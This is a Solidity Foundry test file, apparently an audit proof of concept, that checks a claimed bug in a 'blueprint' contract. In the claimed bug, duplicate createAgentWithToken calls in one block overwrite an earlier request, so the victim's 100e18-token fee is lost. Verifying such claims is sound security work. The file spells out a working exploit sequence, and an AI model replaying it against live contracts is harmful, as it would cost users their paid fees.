// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L08_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address worker = makeAddr("worker");
    bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
    string prop = "base64ProposalAAA";
    string url1 = "https://server1.example";
    string url2 = "https://server2.example";

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        _victim(victim);
        _attacker(worker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
    }

    function exploit() internal override {
        _setup();

        // Request 1: victim pays 100e18
        vm.prank(victim);
        bytes32 rid1 = blueprint.createAgentWithToken(pid, prop, address(0), url1, address(mockToken));

        // Request 2 (same block, same pid/proposal, different serverURL): claim says it succeeds and overwrites rid1
        bool ok2;
        bytes memory ret;
        vm.prank(victim);
        try blueprint.createAgentWithToken(pid, prop, address(0), url2, address(mockToken)) returns (bytes32 r) {
            ok2 = true;
            ret = abi.encode(r);
        } catch {
            ok2 = false;
        }
        assertTrue(ok2, "second createAgent did not succeed -> no overwrite, no lost fees");

        // Worker tries to finalize request 1 (stale/overwritten requestID)
        vm.prank(worker);
        (bool okProof,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitProofOfDeployment.selector, pid, rid1, "proof1")
        );
        vm.prank(worker);
        (bool okPick,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid, rid1)
        );
        // If either path still works for rid1, request 1 is recoverable and fees are not lost.
        assertTrue(!(okProof || okPick), "request 1 still finalizable -> fees not lost");

        // Claimed fund loss: victim paid 200e18 but only one request is usable
        assertEq(mockToken.balanceOf(victim), 800e18, "victim did not lose fee for overwritten request");
    }
}
